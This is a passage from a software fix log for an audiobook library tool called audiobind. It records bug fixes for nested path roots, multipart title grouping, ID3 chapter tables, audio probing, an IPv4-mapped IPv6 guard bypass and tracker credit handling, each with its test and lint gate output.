    `LIBRARY_ROOT (<lib>) and OUTPUT_ROOT (<out>) must not be nested inside one another`. This runs
    before `ensure_dirs()` and the write probe, so a refused layout creates no directories and writes
    nothing. `is_relative_to` compares whole path components, so a sibling such as `/data/library-out`
    next to `/data/library` is still accepted. The check applies in both directions because the brief
    asks to reject "ancestor relationships". With the library inside the output folder, publishing
    writes `Author/Title` folders into the tree that holds the sources.
  - `docs/configuration.md`: the `OUTPUT_ROOT` row now says the two roots must be separate and not
    nested, and that symlinks are followed.
- **Regression** `tests/test_config_preflight.py`, 4 new tests:
  `test_output_inside_library_is_rejected_before_writing`, `test_output_symlinked_into_library_is_rejected`,
  `test_library_inside_output_is_rejected_before_writing` (each also asserts that no state/work
  directory was created and nothing was written), and `test_sibling_with_shared_name_prefix_is_accepted`.

### Regression evidence

With the fix applied, `python3 -m unittest tests.test_config_preflight -v`:

```text
test_library_inside_output_is_rejected_before_writing ... ok
test_output_inside_library_is_rejected_before_writing ... ok
test_output_symlinked_into_library_is_rejected ... ok
test_same_resolved_root_is_rejected_before_writing ... ok
test_sibling_with_shared_name_prefix_is_accepted ... ok
...
Ran 9 tests in 0.025s

OK
```

With `audiobind/config.py` reverted and the tests kept (named stash, applied back by SHA and dropped):

```text
Ran 9 tests in 0.029s

FAILED (failures=3)
```

The three nesting tests fail. The sibling test passes both before and after, as it should.

### Gate (commit `dcd9346`)

`python3 -m unittest discover -s tests -q`:

```text
----------------------------------------------------------------------
Ran 4611 tests in 1017.131s

OK

[exited with code 0]
```

(4607 at the previous pass, plus the 4 new preflight tests.)

`python3 docs/verify-page.py`. Port 8099 was held by another worktree (`OSError: [Errno 98] Address
already in use`), so it ran in-process via runpy with `VERIFY_PORT=8139`:

```text
  ok   asset wizard.419e347e7625e315.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
```

`ruff check . --statistics` (ruff 0.17.4 through `/opt/data/briefs/tools/ruff_stats_s5.py --base=b6e3c36`,
because `ruff` is not on PATH here). The worktree and the base are identical:

```text
1049	E501 	[ ] line-too-long
  26	I001 	[*] unsorted-imports
  21	F401 	[*] unused-import
  16	B905 	[ ] zip-without-explicit-strict
  15	UP031	[ ] printf-string-formatting
   4	F541 	[*] f-string-missing-placeholders
  ...
Found 1144 errors.          (base b6e3c36: Found 1144 errors.; invalid-syntax: 0 in both)
```

`python3 -m tests.matchbench` was not run. The change touches only startup root validation, not
matching, tiering or unit selection.

### Needs decision

- **Existing nested installs will now refuse to start.** An install already running with
  `OUTPUT_ROOT` inside `LIBRARY_ROOT` (or the reverse) fails at startup with the new message instead
  of carrying on. That is what the finding asks for, but it is a behaviour change for upgraders, so
  the owner may want a CHANGELOG line at release.
- **Nesting that only exists on the host is not detectable here.** In Docker, `/library` and `/output`
  are separate bind mounts. If the host folders are nested (for example `/mnt/user/books` →
  `/library` and `/mnt/user/books/m4b` → `/output`), both paths look unrelated inside the container
  and preflight accepts them. Catching that would take a device/inode walk of the library, or a scan-time
  skip for any folder whose `(st_dev, st_ino)` equals the output root's. The owner should decide
  whether that is wanted. It was not added here.
- **`OUTPUT_FALLBACK_ROOTS` is not checked** for overlap with `LIBRARY_ROOT`. It was outside this
  finding, and it is only read, never written.

# FIXES — pass/wq-2026-12-17-support-8

## 2026-12-17-support-8 — MED — Distinct non-Latin book titles collapse into the same multipart group

- **Target** `/opt/data/wt-wq-2026-12-17-support-8`, branch `pass/wq-2026-12-17-support-8`, base `4ea2d39`,
  fix commit `34bada8`.
- **Status** Fixed. The regression tests and the repository gate passed. One item is left for the
  owner (see Needs decision).
- **Source** review-2026-12-17-support-b3ac05d.md. Confirmed at HEAD: `util._NORM_NON_ALNUM_RE =
  re.compile(r"[^a-z0-9]+")`, and `units.group_key()` / `units._part_base()` both fold with `norm()`.
  So `Война Part 1` and `Мир Part 2` each got key `""`, which fell back to `g:<parent>`, and evidence
  `base:`. They landed in one bucket, their ordinals 1 and 2 differ, and they merged into one book.
- **Change**
  - `audiobind/util.py`: moved the shared NFKD / accent / `&` / `_` / apostrophe folding into `_fold()`.
    `norm()` produces exactly the same output as before. New `norm_letters()` does the same folding
    but splits on `[\W_]+`, so letters and digits of every script are kept.
  - `audiobind/units.py`: `group_key()` and `_part_base()` now fold with `norm_letters`, through
    `_group_key(name, fold)` and a `fold` parameter. Matching still uses `norm()` and is unchanged.
  - Key stability: for an all-ASCII name, `norm_letters(x) == norm(x)`, so no existing ASCII key
    changes. A shared bucket's key changes only when its name has letters with no ASCII decomposition
    (Cyrillic, CJK, `ø`, `ß`, …). In that case its pre-fix key forms (prior bucket key, prior old key,
    prior base) are added to `legacy_keys`. `daemon.skip_legacy_keys()` then reports any old state row
    under the old key as "legacy key ownership needs review" instead of silently converting a
    duplicate. The bucket-key formula moved unchanged into `_bucket_keys()` so it can be applied to
    both the old and new forms.
  - Accents still fold as `norm()` folds them, so `й` becomes `и` and the key for `Война` reads `воина`.
  - No doc describes the grouping fold, so no doc changed.
- **Regression** `tests/test_unit_grouping.py::NonLatinTitlesTests` (6 tests): Cyrillic
  `Война Part 1` / `Мир Part 2` stay two books; CJK `三体 Disc 1` / `球状闪电 Disc 2` stay two books; a
  Cyrillic `Война Part 1/2` set still groups; two Cyrillic sets in one parent key apart and carry
  `Автор#parts` as a legacy key; `Søren` keeps `Author#s ren` as a legacy key while ASCII `Other`
  keeps exactly `("Author#other",)`; `norm_letters == norm` on ASCII samples.

### Regression evidence

Before the code change (the `audiobind/` edits set aside, tests kept), `python3 -m unittest tests.test_unit_grouping`:

```text
ERROR: test_grouping_fold_matches_norm_on_ascii (...NonLatinTitlesTests...)   # norm_letters did not exist
FAIL: test_a_latin_letter_without_ascii_decomposition_keeps_its_old_key_as_legacy (...)
FAIL: test_distinct_cjk_titles_with_disc_markers_stay_two_books (...)
FAIL: test_distinct_cyrillic_titles_with_part_markers_stay_two_books (...)
FAIL: test_two_cyrillic_part_sets_share_a_parent_apart (...)
Ran 34 tests in 0.191s
FAILED (failures=4, errors=1)
```

After the fix, `python3 -m unittest tests.test_unit_grouping tests.test_units tests.test_shared_parent`:

```text
Ran 76 tests in 2.399s

OK
```

### Gate (content of `34bada8`)

`python3 -m unittest discover -s tests -q`:

```text
----------------------------------------------------------------------
Ran 4607 tests in 1011.538s

OK

[exited with code 0]
```

`python3 docs/verify-page.py`. Port 8099 was held by another worktree (`OSError: [Errno 98] Address
already in use`), so it ran in-process via runpy with `VERIFY_PORT=8127`:

```text
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
```

(The `watcher test (tracker) failed: AssertionError` line in its output is server logging from the
deliberate fail-closed check. That check reports `ok`, and the same line appears in earlier passes.)

`ruff check . --statistics` (ruff 0.17.4 through `/opt/data/briefs/tools/ruff_stats_s5.py --base=HEAD`;
`ruff` is not on PATH here). The worktree and base `4ea2d39` are identical:

```text
1049	E501 	[ ] line-too-long
  26	I001 	[*] unsorted-imports
  21	F401 	[*] unused-import
  16	B905 	[ ] zip-without-explicit-strict
  ...
Found 1144 errors.          (base: Found 1144 errors.; invalid-syntax: 0 in both)
```

`python3 -m tests.matchbench` and `python3 -m tests.matchbench check` (grouping changed). The bench does
not call `units.group()`, so this shows only that matching did not move:

```text
  baseline          0 decision change(s), 0 regression(s), 0 score-only drift, 0 new wrong pick(s)
GATE: PASS
```

### Needs decision

- **Re-keyed non-Latin shared buckets.** A live library with existing state for a non-Latin multipart
  bucket in a shared parent (old key `parts`) or a Latin name with `ø`/`ß`/`æ` (old key e.g. `s ren`)
  will show the new unit as "legacy key ownership needs review" on the next scan. That is the safe
  default, chosen so nothing converts twice. The owner decides whether to re-adopt those rows. A
  folder that was wrongly merged *without* a shared parent was keyed by the parent path. Its old
  merged row is not linked to the two new units: they are processed as new books, and the old
  merged row (and any merged output it produced) remains for the owner to review and remove.
- **Matching still uses the Latin-only `norm()`.** Non-Latin titles still score 0 similarity in
  `matching.py`. Changing that moves matches, so it needs the `docs/match-testing.md` programme and is
  outside this finding.

## 2026-12-17-support-7 — MED — Multipart books can be merged in reverse disc order

- **Target** `/opt/data/wt-wq-2026-12-17-support-7`, branch `pass/wq-2026-12-17-support-7`, base `cf17140`,
  fix commit `c1cc3ae`.
- **Status** Fixed. The regression and repository gates passed.
- **Source** review-2026-12-17-support-b3ac05d.md. The cited sort was present in `audiobind/units.py`
  `group()`: `members.sort(key=lambda m: natkey(os.path.basename(m["path"])))`.
- **Change** Members of a marked part bucket (evidence `base:`) now sort by the ordinal parsed with
  `_part_marker()`, so `Disc 1`, `CD 2`, `Part 3` merge in that order whatever the marker words sort to.
  `_is_part_set()` already guarantees every member carries a marker and the ordinals differ, so the key
  is total. Single-member (`alone:`) buckets keep the natkey sort. The check uses the evidence prefix,
  not `base`: a folder named only `Disc 1` has an empty base and would otherwise skip the fix.
  `BookUnit.files` follows part order, so the merged audio order follows too. No doc describes part
  ordering, so no doc changed.
- **Regression** `tests/test_unit_grouping.py::GenuinePartsTests`:
  `test_mixed_marker_words_merge_in_ordinal_order` (folders `Disc 1` / `CD 2` / `Part 3`, checks part
  names and `unit.files`) and `test_mixed_marker_loose_files_merge_in_ordinal_order` (loose
  `Book Disc 1.mp3` / `Book CD 2.mp3` at the root).

### Regression evidence

Before the code change, `python3 -m unittest tests.test_unit_grouping -k mixed_marker`:

```text
AssertionError: Lists differ: ['CD 2', 'Disc 1', 'Part 3'] != ['Disc 1', 'CD 2', 'Part 3']
Ran 2 tests in 0.011s
FAILED (failures=2)
```

After the fix, `python3 -m unittest tests.test_unit_grouping`:

```text
Ran 28 tests in 0.199s

OK
```

### Gate (head `c1cc3ae`, runner `/opt/data/briefs/tools/s7_gate.py`)

`python3 -m unittest discover -s tests -q`:

```text
----------------------------------------------------------------------
Ran 4601 tests in 1031.261s

OK

exit 0 (1033s) head=c1cc3ae543af6972c2ca8631aaef39525f5924eb
```

`python3 docs/verify-page.py` (VERIFY_PORT=8197):

```text
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none

exit 0 (2s) head=c1cc3ae543af6972c2ca8631aaef39525f5924eb
```

`python3 -m tests.matchbench` and `python3 -m tests.matchbench check` (grouping changed; the plain bench
never calls `units.group()`), both:

```text
  baseline          0 decision change(s), 0 regression(s), 0 score-only drift, 0 new wrong pick(s)
  search cost       439 catalog searches per run (baseline 439), 0 row(s) moved - score-only, never fails the gate

GATE: PASS
```

`ruff check .` (ruff 0.17.4, not on PATH; `briefs/tools/ruff_stats_s5.py --base=cf17140`): HEAD and base
are identical, 1144 findings — 1049 E501, 26 I001, 21 F401, 16 B905, 15 UP031, 4 F541, 2 each UP032,
B023, W292, UP037, F811, B007, 1 E741. Zero `invalid-syntax`; no new E501.

### Needs decision

None. Note for the owner: units already converted from a mixed-marker set (for example `Disc 1` beside
`CD 2`) before this fix may hold reversed audio; this pass does not re-scan or re-convert them.

## 2026-12-17-support-13 — MED — ID3 chapter tables omit chapters beyond 255

- **Target** `/opt/data/wt-wq-2026-12-17-support-13`, branch `pass/wq-2026-12-17-support-13`, base `cefcee1`.
- **Status** Fixed. The regression and repository gates passed.
- **Source** review-2026-12-17-support-b3ac05d.md. The cited truncation was present in `audiobind/id3.py`.
- **Change** `chapter_frames()` now groups consecutive child IDs into ordered nested CTOC frames with flags
  `0x01`, each with at most 255 children. Each level repeats this grouping until the single ordered
  top-level `toc` (`0x03`) can reference the remaining IDs. All CHAP IDs remain in chapter order.
  A flat CTOC is emitted for up to 255 chapters, with the same encoding as before. The development
  correctness notes now document this requirement.
- **Regression** `tests/test_output_format.py::CtocCapTests` now follows the full CTOC tree and checks
  frame sizes, unique element IDs, flags, child counts, exact ordered chapter IDs and reachability of
  every table. It covers 256 and 300 actual chapters and 10 chapters with a patched limit of 3 to
  exercise more than two table levels. The existing single-chapter and 255-chapter cases remain.

### Regression evidence

Before the code change, `python3 -m unittest tests.test_output_format.CtocCapTests -v`:

```text
FAIL: test_300_chapters_write_a_well_formed_ctoc (tests.test_output_format.CtocCapTests.test_300_chapters_write_a_well_formed_ctoc) (chapters=256)
FAIL: test_300_chapters_write_a_well_formed_ctoc (tests.test_output_format.CtocCapTests.test_300_chapters_write_a_well_formed_ctoc) (chapters=300)
FAIL: test_nested_tables_can_span_multiple_levels (tests.test_output_format.CtocCapTests.test_nested_tables_can_span_multiple_levels)
Ran 3 tests in 0.004s
FAILED (failures=3)
```

After the fix, `python3 -m unittest tests.test_output_format -v` (exit 0):

```text
----------------------------------------------------------------------
Ran 38 tests in 2.932s

OK
```

A separate real-file round trip used FFmpeg to create a disposable 3-second MP3, wrote 300 chapters
through `id3.write_chapters()`, verified chapter titles with ffprobe, and expanded the generated CTOC:

```text
write_chapters mode: appended
ffprobe chapter count: 300
ffprobe last chapter: Chapter 300
Ordered CTOC chapter count: 300
Ordered CTOC last chapter: ch300
```

### Post-commit gate

The code commit tested was `418282c25ef61d227753ab237b815480d63f4788`. This report is included in
that finding's final amended commit. The gate used Python 3.14.9, FFmpeg/FFprobe 7.0.2-static,
Node.js 26.15.1 and Ruff 0.17.8. The required tools were already available outside PATH, so
those directories were added to PATH for the gate. Complete logs are in `/tmp/audiobind-support-13/`.

#### `python3 -m unittest discover -s tests -q` (exit 0)

```text
----------------------------------------------------------------------
Ran 4599 tests in 1059.063s

OK
```

The full log has zero lines beginning with `FAIL:` or `ERROR:`.

#### `python3 docs/verify-page.py` (exit 0)

Ran on the script's supported `VERIFY_PORT=55957` using a disposable database. It reported 249 `ok` checks:

```text
  ok   asset wizard.419e347e7625e315.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
```

#### `ruff check .` (exit 1, existing lint baseline)

Actual `ruff check . --statistics` output:

```text
1049	E501 	[ ] line-too-long
  26	I001 	[*] unsorted-imports
  21	F401 	[*] unused-import
  16	B905 	[ ] zip-without-explicit-strict
  15	UP031	[ ] printf-string-formatting
   4	F541 	[*] f-string-missing-placeholders
   2	B023 	[ ] function-uses-loop-variable
   2	W292 	[*] missing-newline-at-end-of-file
   2	UP037	[*] quoted-annotation
   2	F811 	[*] redefined-while-unused
   2	UP032	[*] str-format
   2	B007 	[ ] unused-loop-control-variable
   1	E741 	[ ] ambiguous-variable-name
Found 1144 errors.
[*] 59 fixable with `--fix` (22 unsafe fixes available with `--fix --unsafe-fixes`).
```

Before/after JSON diagnostics were compared by filename, rule and message. E501 findings were also
compared by their source line text against the parent commit. The comparison reported:

```text
Added lint findings: 0
Removed lint findings: 0
invalid-syntax: 0
E501 baseline: 1049
E501 current: 1049
Added E501 source lines: 0
Removed E501 source lines: 0
```

This satisfies the repository lint gate. Matching, tiering and unit selection are unaffected, so
`tests.matchbench` was outside the required gate for this finding.

### Needs decision

None.

---

# FIXES — pass/wq-2026-12-17-support-12

## 2026-12-17-support-12 — MED — Probe accepts media without an audio stream as readable

- **Target** `/opt/data/wt-wq-2026-12-17-support-12`, branch `pass/wq-2026-12-17-support-12`, base `d40d15d`.
- **Fix commit** `1c76f82 2026-12-17-support-12: require an audio stream before probe reports a duration`.
- **Status** Fixed. Every gate passed. Nothing was pushed, tagged, deployed or version-bumped.
- **Root cause** `probe.probe()` set `duration=_audio_duration(audio) or float(fmt.get("duration") or 0)`.
  When ffprobe listed no audio stream, `audio` was `{}`, so the container duration was used. As a result, a
  video-only file, or a file with no streams at all, came back with a positive duration and `Probe.ok` True.
  `pipeline.audit_unit` then counted it as readable and added it to `hours`, which matching uses, and
  `encode._probe_sources` treated it as measured.
- **Change** In `audiobind/probe.py`, the duration is now 0.0 when `_first_audio_stream` finds no stream with
  `codec_type == "audio"`. The container duration is still the fallback when an audio stream exists but has no
  length of its own (CORE-01d). Callers did not need changes, because a 0 duration already means unmeasured:
  `audit_unit` counts the file in `audit.unreadable`. The output check in `encode.py:1098` probes our own
  m4b/mp3, which always has audio, and it already requires an AAC/MP3 stream separately.
- **Tests**
  - New: `tests/test_probe_audio_stream.py::CoverFirstProbeTests.test_a_video_only_file_is_not_readable_audio`
    (faked ffprobe: video only, video plus cover, no streams).
  - New: `tests/test_probe_audio_stream.py::RealVideoOnlyProbeTests.test_a_real_video_only_file_is_not_measured`
    (a real 2 s mpeg4 video-only file made with ffmpeg).
  - New: `tests/test_duration_like_for_like.py::ProbeDurationTests.test_the_container_only_counts_when_there_is_an_audio_stream`.
  - Updated: `test_no_audio_stream_leaves_the_audio_fields_empty` now expects duration 0.0 and `ok` False, where
    it used to expect 12.0, the old behaviour.
  - Moved: the `[{"codec_name": "mp3"}]` case (a stream with no `codec_type`) was a subtest of
    `test_no_stream_duration_falls_back_to_the_container`. It is now in the new container-only test and expects
    0.0. When asked for `codec_type`, ffprobe always reports it, so an untyped stream is no proof of audio.

### Regression evidence

The new and updated tests were run with the fix to `probe.py` temporarily reversed (`git apply -R`) and then
restored:

```text
$ python3 -m unittest tests.test_probe_audio_stream tests.test_duration_like_for_like
FAIL: test_a_video_only_file_is_not_readable_audio (...) (streams=[{'codec_type': 'video', 'codec_name': 'h264', 'duration': '3600.0'}])
FAIL: test_a_video_only_file_is_not_readable_audio (...) (streams=[{... 'h264' ...}, {'codec_type': 'video', 'codec_name': 'mjpeg'}])
FAIL: test_a_video_only_file_is_not_readable_audio (...) (streams=[])
FAIL: test_no_audio_stream_leaves_the_audio_fields_empty (...)
FAIL: test_a_real_video_only_file_is_not_measured (...)
FAIL: test_the_container_only_counts_when_there_is_an_audio_stream (...) (streams=[{'codec_name': 'mp3'}])
FAIL: test_the_container_only_counts_when_there_is_an_audio_stream (...) (streams=[{'codec_type': 'video', 'codec_name': 'h264'}])
FAIL: test_the_container_only_counts_when_there_is_an_audio_stream (...) (streams=[])
Ran 15 tests in 0.800s
FAILED (failures=8)
```

With the fix:

```text
$ python3 -m unittest tests.test_probe_audio_stream tests.test_duration_like_for_like tests.test_duration_probe_timeout tests.test_ffmpeg_hardening
----------------------------------------------------------------------
Ran 38 tests in 0.876s

OK
```

### Post-commit gate on `1c76f82`

`python3 -m unittest discover -s tests -q` (exit 0, `grep -cE '^(FAIL|ERROR):'` = 0):

```text
----------------------------------------------------------------------
Ran 4598 tests in 1028.491s

OK
```

`python3 docs/verify-page.py`. Port 8099 was in use by another worktree (`OSError: [Errno 98] Address already in
use`), so it ran in-process through runpy with `VERIFY_PORT=8312`:

```text
  ok   asset wizard.419e347e7625e315.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
```

`ruff check . --statistics`. ruff is not on PATH in the sandbox, so this used
`/opt/data/briefs/tools/ruff_stats_s5.py --base=d40d15d` (ruff 0.17.4). Branch and base give the same result,
with zero `invalid-syntax`:

```text
=== HEAD working tree            === base d40d15d
1049  E501 line-too-long         1049  E501
  26  I001                         26  I001
  21  F401                         21  F401
  16  B905                         16  B905
  15  UP031                        15  UP031
   4  F541                          4  F541
   2  UP032 / B023 / W292 / UP037 / F811 / B007 (each, both trees)
   1  E741                          1  E741
Found 1144 errors.               Found 1144 errors.
```

`python3 -m tests.matchbench`. A video-only file's runtime used to feed `audit.hours`, so the bench was run
even though no matching code changed. Note that the bench replays recorded fixtures and does not probe real
files, so it cannot exercise this path directly:

```text
  baseline          0 decision change(s), 0 regression(s), 0 score-only drift, 0 new wrong pick(s)
  search cost       439 catalog searches per run (baseline 439), 0 row(s) moved - score-only, never fails the gate

GATE: PASS
```

### Needs decision

- None required for this finding. For the owner's information: a folder whose only "media" is video now shows
  up as unreadable files (`audit.unreadable`) with 0 h, where before it had a runtime and could reach matching.
  No status, wording or UI was changed for this case. If the owner wants video-only files named explicitly in
  the notes, for example "no audio stream", that would be a separate change.


## 2026-12-17-support-11 — IPv4-mapped IPv6 addresses can bypass the home-IP guard

- **Target** `/opt/data/wt-wq-2026-12-17-support-11`, branch `pass/wq-2026-12-17-support-11`, base `eb0fc34`.
- **Fix commit** `a32fadc 2026-12-17-support-11: canonicalize IPv4-mapped IPv6 in the home-IP guard`.
- **Status** Fixed. Every gate passed. Nothing was pushed, tagged, deployed or version-bumped.
- **Root cause** `egress._same` compared `ipaddress.ip_address(a) == ipaddress.ip_address(b)`, and `ipupdate._ip`
  canonicalised with `str(ipaddress.ip_address(...))`. Neither one unwraps an IPv4-mapped address, so
  `::ffff:192.0.2.1` compared unequal to `192.0.2.1`. The result was that `egress.judge` said `ok` for the home
  connection, and `ipupdate.decide` could offer the home address as the allowed IP.
- **Change** Added `egress.canonical_ip(text)`. It returns the canonical spelling, or `""` when the text is not an
  address, and it reduces an IPv4-mapped IPv6 address to the IPv4 address inside it. `egress._same`,
  `egress._valid` (the probe answer) and `ipupdate._ip` all use it, so both modules canonicalise the same way.
  `ipupdate` now imports `egress` instead of `ipaddress`, and there is no import cycle. The non-address
  fallback is unchanged: `_same` still compares the raw text.
- **Tests** `tests/test_ipupdate.py::TestDecide.test_ipv4_mapped_home_ip_still_refuses`,
  `tests/test_vpn_guard.py::TestEgressModule.test_judge_ipv4_mapped_home_ip_is_the_same_host`,
  `tests/test_vpn_guard.py::TestEgressModule.test_probe_reports_an_ipv4_mapped_answer_as_ipv4`.

### Regression evidence

The new tests were run against the original `egress.py`/`ipupdate.py`, with the source temporarily set aside and then restored:

```text
$ python3 -m unittest tests.test_ipupdate.TestDecide tests.test_vpn_guard.TestEgressModule
----------------------------------------------------------------------
Ran 19 tests in 0.002s

FAILED (failures=3)
```

With the fix:

```text
$ python3 -m unittest tests.test_ipupdate tests.test_vpn_guard
----------------------------------------------------------------------
Ran 123 tests in 9.298s

OK
```

### Post-commit gate on `a32fadc`

`python3 -m unittest discover -s tests -q` (exit 0):

```text
----------------------------------------------------------------------
Ran 4595 tests in 1015.459s

OK
```

`python3 docs/verify-page.py`. Port 8099 was in use by another worktree, so it ran in-process through runpy
with `VERIFY_PORT=8131`:

```text
  ok   asset wizard.419e347e7625e315.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
```

`ruff check . --statistics`. ruff is not on PATH in the sandbox, so this used
`/opt/data/briefs/tools/ruff_stats_s5.py --base=eb0fc34` (ruff 0.17.4). Branch and base give the same result,
with zero `invalid-syntax`:

```text
=== HEAD working tree            === base eb0fc34
1049  E501 line-too-long         1049  E501
  26  I001                         26  I001
  21  F401                         21  F401
  16  B905                         16  B905
  15  UP031                        15  UP031
   4  F541                          4  F541
   2  UP032 / B023 / W292 / UP037 / F811 / B007 (each, both trees)
   1  E741                          1  E741
Found 1144 errors.               Found 1144 errors.
```

The matchbench was not run because no matching, tiering or unit-selection code changed.

### Needs decision

- None required for this finding. Out of scope and not changed: the other spellings that can embed an IPv4
  address are NAT64 `64:ff9b::/96`, 6to4 `2002::/16` and deprecated IPv4-compatible `::a.b.c.d`. They are still
  treated as distinct addresses. The config loader (`config.py` around lines 82 and 971) also still saves a
  mapped home IP in its mapped spelling. That is now harmless because every comparison canonicalises, but the
  owner may want the setting normalised when it is saved.


## 2026-12-17-support-10 — Multipart title guessing removes distinguishing volume numbers

- **Target** `/opt/data/wt-wq-2026-12-17-support-10`, branch `pass/wq-2026-12-17-support-10`, base `12dc3f5`.
- **Fix commit** `13dcd7c 2026-12-17-support-10: preserve volume numbers in multipart title guesses`.
- **Status** Fixed. All required gates passed under the repository’s baseline rules.
- **Change** Shared multipart names now remove the span returned by `_part_marker`, using the same marker as the grouping logic. Library and ingest title guesses preserve `Saga Vol 1` and `Saga Vol 2` independently. The regression also covers an earlier numbered part phrase, a word containing `part`, and a CamelCase marker. Updated the multipart documentation in `docs/using.md`.

### Regression evidence

Two targeted tests against the original implementation failed as expected (exit 1):

```text
FAIL: test_volumes_each_in_parts_stay_apart (tests.test_unit_grouping.CompatibilityNotSizeTests.test_volumes_each_in_parts_stay_apart) (discover='discover_units')
AssertionError: Lists differ: ['Saga', 'Saga'] != ['Saga Vol 1', 'Saga Vol 2']
- ['Saga', 'Saga']
+ ['Saga Vol 1', 'Saga Vol 2']
FAIL: test_volumes_each_in_parts_stay_apart (tests.test_unit_grouping.CompatibilityNotSizeTests.test_volumes_each_in_parts_stay_apart) (discover='discover_ingest_units')
AssertionError: Lists differ: ['Saga', 'Saga'] != ['Saga Vol 1', 'Saga Vol 2']
- ['Saga', 'Saga']
+ ['Saga Vol 1', 'Saga Vol 2']
FAIL: test_shared_bucket_name_removes_only_the_matched_marker (tests.test_unit_grouping.CompatibilityNotSizeTests.test_shared_bucket_name_removes_only_the_matched_marker)
AssertionError: Items in the first set but not the second:
'The De ment'
'The Department Part 3'
Ran 2 tests in 0.019s
FAILED (failures=3)
```

After the fix, `python3 -m unittest tests.test_unit_grouping tests.test_shared_parent -q` exited 0:

```text
----------------------------------------------------------------------
Ran 39 tests in 2.360s

OK
```

### Post-commit gate on `13dcd7c`

#### `python3 -m unittest discover -s tests -q`

Exit 0. Actual final output:

```text
----------------------------------------------------------------------
Ran 4592 tests in 1000.629s

OK
```

#### `python3 docs/verify-page.py`

Exit 0. Used an available loopback port (`VERIFY_PORT=40615`) with the script's throwaway database.

```text
       /assets/wizard.419e347e7625e315.js  12898 bytes, 3503 gzip
  ok   asset wizard.419e347e7625e315.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
```

#### `python3 -m tests.matchbench`

Exit 0. Frozen catalog, 123 corpus rows and 55 adversarial cases.

```text
MATCH BENCH  audiobind 0.26.15  ·  corpus 123 real rows + 55 adversarial cases  ·  frozen catalog 349 responses (323 used, 0 missing)
A corpus admitted   123 graded (110 labelled, 13 out of scope), 0 skipped, 0 bench error(s), 0 unlabelled   admission problems: 0
L label evidence    corroborated 91  consistent 15  contradicted 0  unverifiable 2  n/a 15   failures: 0
D grade safety      wrong@HIGH 0 (known defects 2)   wrong@MEDIUM 0   wrong@LOW/COLL 5   right@HIGH 58   right@MEDIUM 3   right but LOW 38
E explanation       0 violation(s) on the corpus, 0 on adversarial
F decision          would_convert_wrong 0   would_hold_wrong 0   held a wrong pick 0   unverified writes 0   runtime unknown 0   (if AUTO_CONVERT=medium: wrong writes 0)
  baseline          0 decision change(s), 0 regression(s), 0 score-only drift, 0 new wrong pick(s)
  search cost       439 catalog searches per run (baseline 439), 0 row(s) moved - score-only, never fails the gate
GATE: PASS
```

#### `ruff check .`

Ruff 0.17.8, exit 1 due to existing findings. Actual `ruff check . --statistics` output:

```text
1049	E501 	[ ] line-too-long
  26	I001 	[*] unsorted-imports
  21	F401 	[*] unused-import
  16	B905 	[ ] zip-without-explicit-strict
  15	UP031	[ ] printf-string-formatting
   4	F541 	[*] f-string-missing-placeholders
   2	B023 	[ ] function-uses-loop-variable
   2	W292 	[*] missing-newline-at-end-of-file
   2	UP037	[*] quoted-annotation
   2	F811 	[*] redefined-while-unused
   2	UP032	[*] str-format
   2	B007 	[ ] unused-loop-control-variable
   1	E741 	[ ] ambiguous-variable-name
Found 1144 errors.
[*] 59 fixable with `--fix` (22 unsafe fixes available with `--fix --unsafe-fixes`).
```

Compared the pre-fix and post-commit JSON diagnostics by file, code, message and source line:

```text
Added diagnostic/source-line fingerprints: 0
Removed diagnostic/source-line fingerprints: 0
invalid-syntax: 0
E501: 1049
```

The repository's syntax and cosmetic-baseline gate passes. All 1,144 findings were present at the base commit.

Full command output is saved under `/tmp/audiobind-support-10/` (`regression-before.log`, `regression-after.log`, `unit.log`, `verify.log`, `matchbench.log`, `ruff.log`, and the before/after Ruff JSON reports).

### Needs decision

None.

The fix is one commit. This gate report is the only working-tree modification and is kept local as generated evidence.

---

# FIXES — pass/wq-2026-12-20-core-5

## 2026-12-20-core-5 — HIGH — Uncertain tracker handoffs are automatically retried without accounting for possible credit loss

- **Status** Fixed. The required gate passed.
- **Target** `/opt/data/wt-wq-2026-12-20-core-5`, branch `pass/wq-2026-12-20-core-5`, base `46c9c64`.
- **Commit** `ee2701b 2026-12-20-core-5: count uncertain credit spends and hold ambiguous handoffs for explicit Retry`. The gate ran on that commit, and this report is committed separately.
- **Root cause** Suppose a credit download failed after the request had left the process, for example through a timeout, an error answer or a body that was not a torrent. `settle_tracker_handoff` then wrote nothing to `credit_spends` because the intent had no `spent_at` yet. It also parked the row as a plain `error`, and `wishlist_parked_before` handed that row to auto-retry after 24 h, which could spend a second credit. A handoff interrupted by a crash and reconciled at startup had the same gap.
- **What changed**
  - `state.py`
    - Added the column `wishlist.handoff_review` (additive migration, `INTEGER NOT NULL DEFAULT 0`).
    - `settle_tracker_handoff(..., uncertain=True)` handles a handoff that asked for a credit but has no recorded spend. It records that credit in the `credit_spends` ledger with the current timestamp and sets `handoff_review = 1`.
    - `wishlist_parked_before` skips rows that have `handoff_review = 1`.
    - Retry (`wishlist_retry`), re-download (`wishlist_redownload`), re-queue and any `wishlist_set_status(..., "wanted")` clear the flag. Clearing the flag is the explicit resolution.
    - The migration flags existing `error` rows whose note is the old uncertain-handoff text ("a freeleech credit may have been spent" / "needs owner review before retrying"). The ledger is not back-filled for those rows because their spend time is unknown.
  - `watcher.py`
    - A failed download counts as uncertain only when it used a credit **and** the request was sent, meaning `TrackerClient.requests` increased. A credit download refused before sending spends nothing. A failed download that asked for no credit also spends nothing, and both remain eligible for auto-retry. The row note now states which case applies.
    - `_reconcile_handoffs` settles every unresolved handoff as uncertain. A crash during a credit download is now counted as spent; before this fix it counted 0.
    - Sometimes the download client refuses an add, and the presence check itself then fails, so it is unknown whether the torrent is there. That case is now held for review too. Its credit was already recorded.
  - `docs/acquisition.md` replaces the sentence "Auto-retry does not exempt such a row" with the new rule.

### Regression tests

